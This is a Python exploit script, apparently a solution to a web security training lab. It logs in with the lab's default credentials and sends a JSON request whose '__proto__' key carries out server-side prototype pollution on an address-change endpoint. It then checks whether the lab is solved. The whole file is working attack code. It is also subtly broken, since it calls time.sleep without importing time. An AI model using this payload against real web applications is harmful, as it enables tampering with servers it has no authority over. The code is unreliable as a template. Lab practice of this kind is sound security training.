import requests
import sys
import urllib3
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def get_csrf_token(s, url):
    r = s.get(url, verify=False, proxies=proxies)
    soup = BeautifulSoup(r.text, "html.parser")
    token = soup.find("input", {"name": "csrf"})
    if token:
        return token["value"]
    return None

def login(s, url, username, password):
    login_page = url + "/login"
    csrf = get_csrf_token(s, login_page)
    data = {"csrf": csrf,"username": username, "password": password}
    if csrf:
        data["csrf"] = csrf
        r = s.post(login_page, json=data, verify=False, proxies=proxies, timeout=10)
        if f"Your username is: {username}" in r.text:
            return True
    return False

def session_id(s, url):
    r = s.get(url + "/my-account?id=wiener", verify=False, proxies=proxies)
    print("[+] Status code:", r.status_code)
    soup = BeautifulSoup(r.text, "html.parser")
    token = soup.find("input", {"name": "sessionId"})
    if token:
        session = token.get("value")
        print(f"[+] SessionID is: {session}")
        return session
    print("sessionId input not found")
    return None

def pollute(s, url):
    session = session_id(s, url)
    data = {"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":f"{session}","__proto__": {"json spaces":"10"}}
    r = s.post(url + "/my-account/change-address", verify=False, json=data, proxies=proxies, timeout=10)
    print("[*] Performing prototype pollution") 
    return True

def check_solved(s, url, retries=5, delay=1.5):
    for attempt in range(retries):
        r = s.get(url + "/", verify=False, proxies=proxies, timeout=10)
        if "Congratulations" in r.text:
            print("[+] Lab solved!")
            return True
        if attempt < retries - 1:
            time.sleep(delay)
    print("[-] Lab not solved yet")
    return False    
   

def main():
    if len(sys.argv) != 2:
        print(f"[+] Usage: {sys.argv[0]} <URL>")
        sys.exit(0)

    url = sys.argv[1].strip().rstrip("/")
    s = requests.Session()

    if not login(s, url, "wiener", "peter"):
        print("[-] Login failed")
        return False
    print("[+] Logged in as wiener")

    pollute(s, url)
    check_solved(s, url)

if __name__ == "__main__":
    main()